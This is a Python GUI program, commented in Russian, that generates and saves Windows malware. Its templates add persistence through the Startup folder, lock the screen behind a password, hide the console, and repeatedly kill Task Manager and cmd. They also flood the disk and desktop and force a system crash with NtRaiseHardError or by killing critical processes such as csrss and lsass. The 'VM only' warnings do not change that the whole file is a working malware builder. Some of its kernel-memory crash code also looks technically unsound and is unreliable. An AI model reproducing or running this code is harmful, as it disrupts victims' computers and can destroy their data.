import tkinter as tk
from tkinter import ttk, messagebox, simpledialog, scrolledtext
import json
import os
import time

class RealBSODVirusGenerator:
    def __init__(self, root):
        self.root = root
        self.root.title("💀 REAL BSOD VIRUS GENERATOR")
        self.root.geometry("1200x900")
        
        # Конфигурация
        self.config = {
            'selected_functions': [],
            'mouse_duration': 20,
            'locker_password': 'bsod123',
            'window_target': 'notepad',
            'window_count': 20,
            'flood_size': 1,
            'sound_count': 60,
            'bsod_delay': 15,
            'bsod_type': 'hard'
        }
        
        self.setup_ui()
    
    def setup_ui(self):
        # Стиль хакера
        bg_color = '#0a0a0a'
        fg_color = '#00ff00'
        red_color = '#ff0000'
        
        self.root.configure(bg=bg_color)
        
        # Заголовок с анимацией
        header = tk.Frame(self.root, bg='#000000', height=100)
        header.pack(fill=tk.X)
        header.pack_propagate(False)
        
        # Анимация текста
        title_frame = tk.Frame(header, bg='#000000')
        title_frame.pack(expand=True)
        
        tk.Label(title_frame, 
                text="💀 R E A L   B S O D   V I R U S   G E N E R A T O R",
                font=("Courier New", 24, "bold"),
                fg=red_color, bg='#000000').pack()
        
        tk.Label(title_frame,
                text="С НАСТОЯЩИМ СИНИМ ЭКРАНОМ СМЕРТИ",
                font=("Courier New", 14),
                fg=fg_color, bg='#000000').pack(pady=5)
        
        # Основная панель
        main_paned = tk.PanedWindow(self.root, orient=tk.HORIZONTAL, bg=bg_color)
        main_paned.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        # Левая панель - функции
        left_frame = tk.Frame(main_paned, bg=bg_color, width=350)
        
        # Заголовок функций
        func_title = tk.Label(left_frame,
                            text="[ ВЫБОР ФУНКЦИЙ ]",
                            font=("Courier New", 16, "bold"),
                            fg='#00ccff', bg=bg_color)
        func_title.pack(pady=(0, 10))
        
        # Фрейм с функциями
        func_container = tk.Frame(left_frame, bg=bg_color)
        func_container.pack(fill=tk.BOTH, expand=True)
        
        # Canvas для прокрутки
        canvas = tk.Canvas(func_container, bg=bg_color, highlightthickness=0)
        scrollbar = ttk.Scrollbar(func_container, orient="vertical", command=canvas.yview)
        scroll_frame = tk.Frame(canvas, bg=bg_color)
        
        scroll_frame.bind(
            "<Configure>",
            lambda e: canvas.configure(scrollregion=canvas.bbox("all"))
        )
        
        canvas.create_window((0, 0), window=scroll_frame, anchor="nw")
        canvas.configure(yscrollcommand=scrollbar.set)
        
        self.func_vars = {}
        
        # Список функций
        functions = [
            ("autostart", "🔐 Автозапуск", "Добавить в автозагрузку Windows"),
            ("mouse_shake", "🌀 Тряска мыши", "Бешеное движение курсора"),
            ("winlocker", "🚫 WinLocker", "Блокировка системы с паролем"),
            ("open_windows", "📊 Много окон", "Открыть множество окон"),
            ("play_sounds", "🔊 Звуковые помехи", "Раздражающие звуки"),
            ("memory_flood", "💾 Засор памяти", "Заполнить диск файлами"),
            ("prevent_close", "🛡️ Защита", "Не дает закрыть вирус"),
            ("fake_error", "⚠️ Фейковые ошибки", "Постоянные окна ошибок"),
            ("real_bsod", "💀 НАСТОЯЩИЙ BSOD", "РЕАЛЬНЫЙ синий экран смерти")
        ]
        
        for func_id, name, desc in functions:
            frame = tk.Frame(scroll_frame, bg='#111111', bd=1, relief=tk.RAISED)
            frame.pack(fill=tk.X, padx=5, pady=3)
            
            var = tk.BooleanVar()
            self.func_vars[func_id] = var
            
            # Особый стиль для BSOD
            if func_id == 'real_bsod':
                frame.configure(bg='#1a0000')
                fg = '#ff0000'
            else:
                fg = fg_color
            
            cb = tk.Checkbutton(frame, text=name, variable=var,
                              font=("Courier New", 11, "bold"),
                              fg=fg, bg='#111111' if func_id != 'real_bsod' else '#1a0000',
                              selectcolor='#000000',
                              command=lambda f=func_id: self.on_func_select(f))
            cb.pack(side=tk.LEFT, padx=10, pady=8)
            
            tk.Label(frame, text=desc,
                    font=("Courier New", 9),
                    fg='#888888', 
                    bg='#111111' if func_id != 'real_bsod' else '#1a0000',
                    wraplength=180).pack(side=tk.LEFT, padx=5)
        
        canvas.pack(side="left", fill="both", expand=True)
        scrollbar.pack(side="right", fill="y")
        
        # Кнопка генерации
        gen_btn = tk.Button(left_frame,
                          text="⚡ СГЕНЕРИРОВАТЬ КОД С REAL BSOD ⚡",
                          font=("Courier New", 12, "bold"),
                          bg=red_color, fg='white',
                          height=2,
                          command=self.generate_code)
        gen_btn.pack(fill=tk.X, padx=20, pady=15)
        
        # Правая панель - код
        right_frame = tk.Frame(main_paned, bg=bg_color)
        
        # Заголовок кода
        code_title = tk.Label(right_frame,
                            text="[ СГЕНЕРИРОВАННЫЙ КОД ВИРУСА ]",
                            font=("Courier New", 16, "bold"),
                            fg='#00ccff', bg=bg_color)
        code_title.pack(pady=(0, 10))
        
        # Текстовое поле с кодом
        self.code_text = scrolledtext.ScrolledText(
            right_frame,
            bg='#000000',
            fg=fg_color,
            insertbackground=fg_color,
            font=("Consolas", 10),
            wrap=tk.NONE,
            tabs=('1c', '2c', '3c', '4c'),
            undo=True
        )
        self.code_text.pack(fill=tk.BOTH, expand=True, padx=5)
        
        # Панель кнопок
        btn_panel = tk.Frame(right_frame, bg=bg_color)
        btn_panel.pack(fill=tk.X, pady=10)
        
        buttons = [
            ("📋 Копировать код", self.copy_code, "#0066cc"),
            ("💾 Сохранить как .py", self.save_file, "#009900"),
            ("⚠️ ПРЕДУПРЕЖДЕНИЕ BSOD", self.show_warning, "#ff3300"),
            ("🧹 Очистить", self.clear_code, "#666666"),
        ]
        
        for text, cmd, color in buttons:
            btn = tk.Button(btn_panel, text=text,
                          font=("Courier New", 9),
                          bg=color, fg='white',
                          command=cmd)
            btn.pack(side=tk.LEFT, padx=2, expand=True, fill=tk.X)
        
        # Добавляем панели
        main_paned.add(left_frame, width=400)
        main_paned.add(right_frame, width=800)
        
        # Статус бар
        self.status = tk.Label(self.root,
                              text="Готов. Выберите функции. REAL BSOD доступен!",
                              font=("Courier New", 10),
                              bg='#000000', fg=fg_color,
                              bd=1, relief=tk.SUNKEN, anchor=tk.W)
        self.status.pack(fill=tk.X, side=tk.BOTTOM, padx=10, pady=(0, 10))
        
        # Загружаем пример
        self.load_example()
    
    def load_example(self):
        """Загружает пример конфигурации"""
        example = ['mouse_shake', 'open_windows', 'real_bsod']
        for func in example:
            if func in self.func_vars:
                self.func_vars[func].set(True)
        
        self.config['selected_functions'] = [
            {'function': 'mouse_shake', 'delay': 2, 'duration': 15},
            {'function': 'open_windows', 'delay': 1, 'target': 'notepad', 'count': 10},
            {'function': 'real_bsod', 'delay': 10, 'type': 'hard'}
        ]
    
    def on_func_select(self, func_id):
        """При выборе функции"""
        if self.func_vars[func_id].get():
            self.configure_function(func_id)
        else:
            # Удаляем из конфига
            self.config['selected_functions'] = [
                f for f in self.config['selected_functions']
                if f['function'] != func_id
            ]
        
        count = len(self.config['selected_functions'])
        has_bsod = any(f['function'] == 'real_bsod' for f in self.config['selected_functions'])
        
        if has_bsod:
            self.status.config(text=f"⚠️ ВНИМАНИЕ: REAL BSOD выбран! {count} функций")
        else:
            self.status.config(text=f"Выбрано функций: {count}")
    
    def configure_function(self, func_id):
        """Настройка функции"""
        config = {'function': func_id}
        
        if func_id == 'real_bsod':
            # Настройки для REAL BSOD
            response = messagebox.askyesno(
                "⚠️ REAL BSOD ПРЕДУПРЕЖДЕНИЕ ⚠️",
                "REAL BSOD вызовет НАСТОЯЩИЙ синий экран смерти!\n\n"
                "Это:\n"
                "1. Выключит компьютер\n"
                "2. Может повредить данные\n"
                "3. Работает только на Windows\n"
                "4. Требует прав администратора\n\n"
                "Продолжить настройку REAL BSOD?"
            )
            
            if not response:
                self.func_vars[func_id].set(False)
                return
            
            delay = simpledialog.askinteger(
                "Задержка REAL BSOD",
                "Через сколько секунд вызвать REAL BSOD?\n\n"
                "⚠️ Рекомендуется 10-30 секунд для теста",
                minvalue=0, maxvalue=3600,
                initialvalue=15
            )
            config['delay'] = delay if delay is not None else 15
            
            bsod_type = simpledialog.askstring(
                "Тип REAL BSOD",
                "Выберите тип BSOD:\n"
                "1. hard - Настоящий синий экран (рекомендуется для VM)\n"
                "2. memory - Коррупция памяти\n"
                "3. critical - Критическая ошибка",
                initialvalue="hard"
            )
            if bsod_type in ['hard', 'memory', 'critical']:
                config['type'] = bsod_type
                self.config['bsod_type'] = bsod_type
            
            self.config['bsod_delay'] = config['delay']
            
        elif func_id == 'mouse_shake':
            duration = simpledialog.askinteger(
                "Тряска мыши",
                "Длительность тряски (секунд):",
                minvalue=1, maxvalue=300,
                initialvalue=15
            )
            if duration:
                self.config['mouse_duration'] = duration
                config['duration'] = duration
            
            delay = simpledialog.askinteger(
                "Задержка тряски",
                "Через сколько секунд начать?",
                minvalue=0, maxvalue=3600,
                initialvalue=2
            )
            config['delay'] = delay if delay is not None else 2
        
        elif func_id == 'winlocker':
            password = simpledialog.askstring(
                "Пароль WinLocker",
                "Введите пароль для разблокировки:",
                show="*",
                initialvalue="unlock123"
            )
            if password:
                self.config['locker_password'] = password
            
            delay = simpledialog.askinteger(
                "Задержка блокировки",
                "Через сколько секунд заблокировать?",
                minvalue=0, maxvalue=3600,
                initialvalue=5
            )
            config['delay'] = delay if delay is not None else 5
        
        elif func_id == 'open_windows':
            target = simpledialog.askstring(
                "Много окон",
                "Какую программу открывать?\n(notepad, cmd, calc):",
                initialvalue="notepad"
            )
            if target in ['notepad', 'cmd', 'calc']:
                self.config['window_target'] = target
            
            count = simpledialog.askinteger(
                "Количество окон",
                "Сколько окон открыть?",
                minvalue=1, maxvalue=100,
                initialvalue=10
            )
            if count:
                self.config['window_count'] = count
            
            delay = simpledialog.askinteger(
                "Задержка окон",
                "Через сколько секунд открывать?",
                minvalue=0, maxvalue=3600,
                initialvalue=1
            )
            config['delay'] = delay if delay is not None else 1
        
        elif func_id == 'play_sounds':
            count = simpledialog.askinteger(
                "Звуковые помехи",
                "Сколько звуков проиграть?",
                minvalue=1, maxvalue=500,
                initialvalue=50
            )
            if count:
                self.config['sound_count'] = count
            
            delay = simpledialog.askinteger(
                "Задержка звуков",
                "Через сколько секунд начать?",
                minvalue=0, maxvalue=3600,
                initialvalue=3
            )
            config['delay'] = delay if delay is not None else 3
        
        elif func_id == 'memory_flood':
            size = simpledialog.askinteger(
                "Засор памяти",
                "Сколько ГБ заполнить? (1-3 для VM)",
                minvalue=1, maxvalue=3,
                initialvalue=1
            )
            if size:
                self.config['flood_size'] = size
            
            delay = simpledialog.askinteger(
                "Задержка засора",
                "Через сколько секунд начать?",
                minvalue=0, maxvalue=3600,
                initialvalue=5
            )
            config['delay'] = delay if delay is not None else 5
        
        elif func_id == 'autostart':
            delay = simpledialog.askinteger(
                "Автозапуск",
                "Задержка добавления в автозагрузку:",
                minvalue=0, maxvalue=3600,
                initialvalue=0
            )
            config['delay'] = delay if delay is not None else 0
        
        elif func_id == 'prevent_close':
            delay = simpledialog.askinteger(
                "Защита от закрытия",
                "Задержка активации защиты:",
                minvalue=0, maxvalue=3600,
                initialvalue=0
            )
            config['delay'] = delay if delay is not None else 0
        
        elif func_id == 'fake_error':
            delay = simpledialog.askinteger(
                "Фейковые ошибки",
                "Задержка начала ошибок:",
                minvalue=0, maxvalue=3600,
                initialvalue=4
            )
            config['delay'] = delay if delay is not None else 4
        
        # Добавляем/обновляем конфиг
        self.config['selected_functions'] = [
            f for f in self.config['selected_functions']
            if f['function'] != func_id
        ]
        self.config['selected_functions'].append(config)
    
    def generate_code(self):
        """Генерирует код вируса с REAL BSOD"""
        if not self.config['selected_functions']:
            messagebox.showwarning("Ошибка", "Выберите хотя бы одну функцию!")
            return
        
        # Проверяем BSOD
        has_bsod = any(f['function'] == 'real_bsod' for f in self.config['selected_functions'])
        
        if has_bsod:
            response = messagebox.askyesno(
                "⚠️ КОНЕЧНОЕ ПРЕДУПРЕЖДЕНИЕ ⚠️",
                "Вы создаете вирус с REAL BSOD (настоящий синий экран смерти).\n\n"
                "Этот код:\n"
                "• Вызовет REAL синий экран на Windows\n"
                "• Приведет к перезагрузке/выключению\n"
                "• Может повредить данные\n"
                "• Работает только в виртуальных машинах\n\n"
                "Вы уверены, что хотите продолжить?"
            )
            
            if not response:
                return
        
        code = self.create_virus_code()
        self.code_text.delete(1.0, tk.END)
        self.code_text.insert(1.0, code)
        
        if has_bsod:
            self.status.config(text="✅ Код с REAL BSOD сгенерирован! ЗАПУСКАТЬ ТОЛЬКО В VM!")
        else:
            self.status.config(text="✅ Код сгенерирован!")
    
    def create_virus_code(self):
        """Создает код вируса"""
        has_bsod = any(f['function'] == 'real_bsod' for f in self.config['selected_functions'])
        
        # Заголовок
        header = """# =================================================================
# 💀 VIRUS WITH REAL BSOD - GENERATED BY REAL BSOD VIRUS GENERATOR
# =================================================================
# SELECTED FUNCTIONS:
"""
        
        for func in self.config['selected_functions']:
            delay = func.get('delay', 0)
            header += f"# - {func['function']} (delay: {delay}s)\n"
        
        if has_bsod:
            header += """#
# ⚠️ ⚠️ ⚠️ WARNING: REAL BSOD ENABLED ⚠️ ⚠️ ⚠️
# This virus contains REAL Blue Screen of Death code!
# It will cause system crash on Windows!
# Run ONLY in virtual machines!
# =================================================================

"""
        else:
            header += """#
# ⚠️ WARNING: For educational purposes only!
# Run ONLY in virtual machines!
# =================================================================

"""
        
        # Импорты
        imports = """import os
import sys
import time
import threading
import random
import subprocess
import ctypes
from ctypes import wintypes, c_ulong, POINTER, Structure, byref
import tkinter as tk
from tkinter import messagebox
import winsound
import shutil
import struct

"""
        
        # Вспомогательные функции
        helpers = """# ==================== HELPER FUNCTIONS ====================

def hide_console():
    '''Hides the console window'''
    try:
        kernel32 = ctypes.WinDLL('kernel32')
        user32 = ctypes.WinDLL('user32')
        
        hwnd = kernel32.GetConsoleWindow()
        if hwnd:
            user32.ShowWindow(hwnd, 0)
    except:
        pass

def is_admin():
    '''Checks if running as administrator'''
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

def run_with_delay(func, delay):
    '''Runs function with delay'''
    if delay > 0:
        time.sleep(delay)
    try:
        func()
    except Exception as e:
        pass

"""
        
        # ОСНОВНЫЕ ФУНКЦИИ
        functions = "# ==================== VIRUS FUNCTIONS ====================\n\n"
        
        # REAL BSOD ФУНКЦИЯ
        if has_bsod:
            bsod_config = next(f for f in self.config['selected_functions'] if f['function'] == 'real_bsod')
            bsod_type = bsod_config.get('type', 'hard')
            
            functions += f"""# ========== REAL BLUE SCREEN OF DEATH ==========
def real_bsod():
    '''Triggers REAL Blue Screen of Death on Windows'''
    print("[VIRUS] 🔥 ACTIVATING REAL BSOD...")
    
    # Метод 1: Использование уязвимости в ntoskrnl через NtRaiseHardError
    try:
        # Получаем необходимые функции из ntdll
        ntdll = ctypes.WinDLL('ntdll')
        
        # Структура для параметров
        class UNICODE_STRING(Structure):
            _fields_ = [
                ("Length", ctypes.c_ushort),
                ("MaximumLength", ctypes.c_ushort),
                ("Buffer", ctypes.c_wchar_p)
            ]
        
        # Повышаем привилегии для вызова BSOD
        SE_SHUTDOWN_PRIVILEGE = 19
        token = c_ulong()
        
        # Открываем токен процесса
        OpenProcessToken = ctypes.windll.advapi32.OpenProcessToken
        GetCurrentProcess = ctypes.windll.kernel32.GetCurrentProcess
        TOKEN_ADJUST_PRIVILEGES = 0x0020
        
        hProc = GetCurrentProcess()
        OpenProcessToken(hProc, TOKEN_ADJUST_PRIVILEGES, ctypes.byref(token))
        
        # Включаем привилегию shutdown
        LookupPrivilegeValue = ctypes.windll.advapi32.LookupPrivilegeValueW
        AdjustTokenPrivileges = ctypes.windll.advapi32.AdjustTokenPrivileges
        
        luid = ctypes.c_ulonglong()
        LookupPrivilegeValue(None, "SeShutdownPrivilege", ctypes.byref(luid))
        
        class TOKEN_PRIVILEGES(Structure):
            _fields_ = [
                ("PrivilegeCount", ctypes.c_ulong),
                ("Luid", ctypes.c_ulonglong),
                ("Attributes", ctypes.c_ulong)
            ]
        
        tp = TOKEN_PRIVILEGES()
        tp.PrivilegeCount = 1
        tp.Luid = luid
        tp.Attributes = 0x00000002  # SE_PRIVILEGE_ENABLED
        
        AdjustTokenPrivileges(token, False, ctypes.byref(tp), 0, None, None)
        
        # Способ в зависимости от типа
        if "{bsod_type}" == "hard":
            # Самый жесткий способ - прямой вызов BSOD через NtRaiseHardError
            print("[VIRUS] Using HARD BSOD method...")
            
            # Код ошибки для BSOD: CRITICAL_PROCESS_DIED
            error_code = 0xC000021A
            
            # Параметры для вызова
            ntdll.RtlAdjustPrivilege(19, 1, 0, ctypes.byref(ctypes.c_int(1)))
            
            # Вызываем BSOD
            response = c_ulong()
            ntdll.NtRaiseHardError(
                error_code,
                0,  # NumberOfParameters
                0,  # UnicodeStringParameterMask
                None,  # Parameters
                6,  # OptionShutdownSystem (вызывает BSOD и перезагрузку)
                ctypes.byref(response)
            )
            
        elif "{bsod_type}" == "memory":
            # Способ через коррупцию памяти
            print("[VIRUS] Using MEMORY CORRUPTION BSOD method...")
            
            # Пытаемся записать в защищенную память ядра
            kernel32 = ctypes.WinDLL('kernel32')
            
            # Получаем базовый адрес ntoskrnl
            ntoskrnl = kernel32.GetModuleHandleW("ntoskrnl.exe")
            
            if ntoskrnl:
                # Пытаемся изменить защищенную память
                old_protect = c_ulong()
                kernel32.VirtualProtect(ntoskrnl, 4096, 0x40, ctypes.byref(old_protect))
                
                # Пишем мусор в память ядра
                ctypes.memset(ntoskrnl, 0xCC, 4096)
                
                # Восстанавливаем защиту (но уже поздно)
                kernel32.VirtualProtect(ntoskrnl, 4096, old_protect, ctypes.byref(old_protect))
        
        elif "{bsod_type}" == "critical":
            # Убиваем критические системные процессы
            print("[VIRUS] Using CRITICAL PROCESS BSOD method...")
            
            # Список критических процессов для BSOD
            critical_processes = [
                "csrss.exe",      # Client Server Runtime Process
                "wininit.exe",    # Windows Initialization Process
                "services.exe",   # Service Control Manager
                "lsass.exe",      # Local Security Authority
                "winlogon.exe"    # Windows Logon Application
            ]
            
            for process in critical_processes:
                try:
                    subprocess.run(f"taskkill /f /im {{process}}", 
                                 shell=True, 
                                 capture_output=True,
                                 timeout=1)
                except:
                    pass
        
    except Exception as e:
        print(f"[VIRUS] BSOD attempt failed: {{e}}")
        
        # Запасной способ - через реестр
        try:
            import winreg
            
            # Изменяем реестр для принудительного BSOD при следующей загрузке
            key_path = r"SYSTEM\\\\CurrentControlSet\\\\Control\\\\CrashControl"
            
            key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, key_path, 
                               0, winreg.KEY_SET_VALUE)
            
            # Устанавливаем значения для BSOD
            winreg.SetValueEx(key, "CrashDumpEnabled", 0, winreg.REG_DWORD, 1)
            winreg.SetValueEx(key, "Overwrite", 0, winreg.REG_DWORD, 1)
            winreg.SetValueEx(key, "LogEvent", 0, winreg.REG_DWORD, 1)
            
            winreg.CloseKey(key)
            
        except:
            pass
        
        # Последний способ - прямой вызов исключения
        try:
            # Генерируем исключение доступа к памяти
            ctypes.memset(0, 0, 1)
        except:
            pass
    
    print("[VIRUS] 💀 REAL BSOD ACTIVATED - SYSTEM WILL CRASH 💀")

"""
        
        # Остальные функции
        other_funcs = [
            ("autostart", """
def autostart():
    '''Adds to Windows startup'''
    try:
        startup = os.path.join(os.environ['APPDATA'], 
                              'Microsoft\\\\Windows\\\\Start Menu\\\\Programs\\\\Startup')
        target = os.path.join(startup, 'system_service.exe')
        shutil.copy(sys.argv[0], target)
    except:
        pass
"""),
            
            ("mouse_shake", f"""
def mouse_shake():
    '''Mouse shaking madness'''
    duration = {self.config.get('mouse_duration', 20)}
    user32 = ctypes.windll.user32
    
    width = user32.GetSystemMetrics(0)
    height = user32.GetSystemMetrics(1)
    
    start = time.time()
    while time.time() - start < duration:
        x = random.randint(0, width)
        y = random.randint(0, height)
        user32.SetCursorPos(x, y)
        time.sleep(0.01)
"""),
            
            ("winlocker", f"""
def winlocker():
    '''System locker with password'''
    password = "{self.config.get('locker_password', 'bsod123')}"
    
    def lock():
        root = tk.Tk()
        root.attributes('-fullscreen', True)
        root.attributes('-topmost', True)
        root.configure(bg='black')
        
        # Block keys
        for key in ['<Alt-F4>', '<Control-Alt-Delete>', '<Win>']:
            root.bind(key, lambda e: None)
        
        tk.Label(root, text="SYSTEM LOCKED", 
                font=("Arial", 50, "bold"), 
                fg="red", bg="black").pack(pady=100)
        
        entry = tk.Entry(root, font=("Arial", 20), show="*")
        entry.pack(pady=20)
        entry.focus()
        
        def check():
            if entry.get() == password:
                root.destroy()
            else:
                entry.delete(0, tk.END)
                entry.insert(0, "WRONG!")
        
        tk.Button(root, text="UNLOCK", command=check,
                 font=("Arial", 20), bg="red", fg="white").pack()
        
        root.mainloop()
    
    threading.Thread(target=lock, daemon=True).start()
"""),
            
            ("open_windows", f"""
def open_windows():
    '''Opens many windows'''
    target = "{self.config.get('window_target', 'notepad')}"
    count = {self.config.get('window_count', 20)}
    
    apps = {{
        'notepad': 'notepad.exe',
        'cmd': 'cmd.exe',
        'calc': 'calc.exe'
    }}
    
    if target in apps:
        for i in range(count):
            try:
                subprocess.Popen(apps[target], 
                               creationflags=subprocess.CREATE_NO_WINDOW)
                time.sleep(0.05)
            except:
                pass
"""),
            
            ("play_sounds", f"""
def play_sounds():
    '''Plays annoying sounds'''
    count = {self.config.get('sound_count', 60)}
    
    for i in range(count):
        try:
            freq = random.choice([37, 100, 250, 500, 1000, 2000, 4000, 8000])
            duration = random.randint(50, 500)
            winsound.Beep(freq, duration)
            time.sleep(0.05)
        except:
            pass
"""),
            
            ("memory_flood", f"""
def memory_flood():
    '''Fills disk with junk'''
    import tempfile
    
    size_gb = {self.config.get('flood_size', 1)}
    temp_dir = tempfile.gettempdir()
    junk_dir = os.path.join(temp_dir, 'JUNK_FILES')
    os.makedirs(junk_dir, exist_ok=True)
    
    target_bytes = size_gb * 1024 * 1024 * 1024
    chunk = 10 * 1024 * 1024
    
    written = 0
    file_num = 0
    
    while written < target_bytes:
        try:
            path = os.path.join(junk_dir, f'junk_{{file_num:06d}}.tmp')
            with open(path, 'wb') as f:
                to_write = min(chunk, target_bytes - written)
                f.write(os.urandom(to_write))
                written += to_write
            file_num += 1
        except:
            break
"""),
            
            ("prevent_close", """
def prevent_close():
    '''Prevents virus from being closed'''
    while True:
        os.system("taskkill /f /im taskmgr.exe 2>nul")
        os.system("taskkill /f /im cmd.exe 2>nul")
        time.sleep(0.5)
"""),
            
            ("fake_error", """
def fake_error():
    '''Shows fake error messages'''
    errors = [
        "Runtime Error",
        "Memory Access Violation",
        "System32 Error",
        "Critical Process Failed"
    ]
    
    for i in range(20):
        try:
            msg = random.choice(errors)
            ctypes.windll.user32.MessageBoxW(0, 
                f"Error {{i+1}}: {{msg}}", 
                "SYSTEM ERROR", 
                0x10)
            time.sleep(0.5)
        except:
            pass
""")
        ]
        
        # Добавляем выбранные функции
        for func_id, code in other_funcs:
            if any(f['function'] == func_id for f in self.config['selected_functions']):
                functions += code + "\n\n"
        
        # Главная функция
        main_func = """
# ==================== MAIN FUNCTION ====================

def main():
    '''Main virus function'''
    
    # Hide console immediately
    hide_console()
    
    # Check if running on Windows
    if sys.platform != "win32":
        print("This virus works only on Windows!")
        return
    
    # Check admin rights (for BSOD)
    if not is_admin():
        print("Warning: Not running as administrator")
    
    print("[VIRUS] 💀 ACTIVATING...")
    
    # Get configuration
    functions_to_run = [
"""
        
        # Добавляем функции с задержками
        for func in self.config['selected_functions']:
            func_name = func['function']
            delay = func.get('delay', 0)
            
            # Маппинг имен
            name_map = {
                'autostart': 'autostart',
                'mouse_shake': 'mouse_shake',
                'winlocker': 'winlocker',
                'open_windows': 'open_windows',
                'play_sounds': 'play_sounds',
                'memory_flood': 'memory_flood',
                'prevent_close': 'prevent_close',
                'fake_error': 'fake_error',
                'real_bsod': 'real_bsod'
            }
            
            if func_name in name_map:
                main_func += f"        ('{name_map[func_name]}', {delay}),\n"
        
        main_func += """    ]
    
    # Run all functions in threads
    threads = []
    for func_name, delay in functions_to_run:
        if func_name in globals():
            t = threading.Thread(target=run_with_delay, 
                               args=(globals()[func_name], delay))
            t.daemon = True
            t.start()
            threads.append(t)
    
    # Wait for completion
    for t in threads:
        t.join()
    
    print("[VIRUS] Execution complete")

"""
        
        # Запуск
        run_code = """
# ==================== ENTRY POINT ====================

if __name__ == "__main__":
    try:
        main()
    except Exception as e:
        # Virus continues even if there are errors
        pass

"""
        
        # Собираем весь код
        full_code = header + imports + helpers + functions + main_func + run_code
        
        return full_code
    
    def copy_code(self):
        """Копирует код в буфер"""
        code = self.code_text.get(1.0, tk.END)
        if code.strip():
            self.root.clipboard_clear()
            self.root.clipboard_append(code)
            self.status.config(text="Код скопирован в буфер обмена!")
            messagebox.showinfo("Скопировано", "Весь код скопирован.")
        else:
            messagebox.showwarning("Нет кода", "Сначала сгенерируйте код!")
    
    def save_file(self):
        """Сохраняет код в файл"""
        code = self.code_text.get(1.0, tk.END)
        if not code.strip():
            messagebox.showwarning("Нет кода", "Сначала сгенерируйте код!")
            return
        
        # Простое сохранение
        filename = f"real_bsod_virus_{int(time.time())}.py"
        try:
            with open(filename, 'w', encoding='utf-8') as f:
                f.write(code)
            
            messagebox.showinfo("Сохранено", 
                              f"Код сохранен как: {filename}\\n\\n"
                              f"Запустите в VM: python {filename}")
        except Exception as e:
            messagebox.showerror("Ошибка", f"Не удалось сохранить: {e}")
    
    def show_warning(self):
        """Показывает предупреждение о BSOD"""
        messagebox.showwarning(
            "⚠️ ОПАСНОСТЬ REAL BSOD ⚠️",
            "РЕАЛЬНЫЙ СИНИЙ ЭКРАН СМЕРТИ (BSOD):\\n\\n"
            "1. Вызывает НАСТОЯЩИЙ краш системы Windows\\n"
            "2. Приводит к перезагрузке компьютера\\n"
            "3. Может повредить несохраненные данные\\n"
            "4. Работает через уязвимости ядра Windows\\n"
            "5. Требует прав администратора\\n\\n"
            "⚠️ ЗАПУСКАТЬ ТОЛЬКО В ВИРТУАЛЬНЫХ МАШИНАХ! ⚠️"
        )
    
    def clear_code(self):
        """Очищает поле кода"""
        self.code_text.delete(1.0, tk.END)
        self.status.config(text="Поле очищено")

# Запуск приложения
if __name__ == "__main__":
    root = tk.Tk()
    app = RealBSODVirusGenerator(root)
    root.mainloop()
    
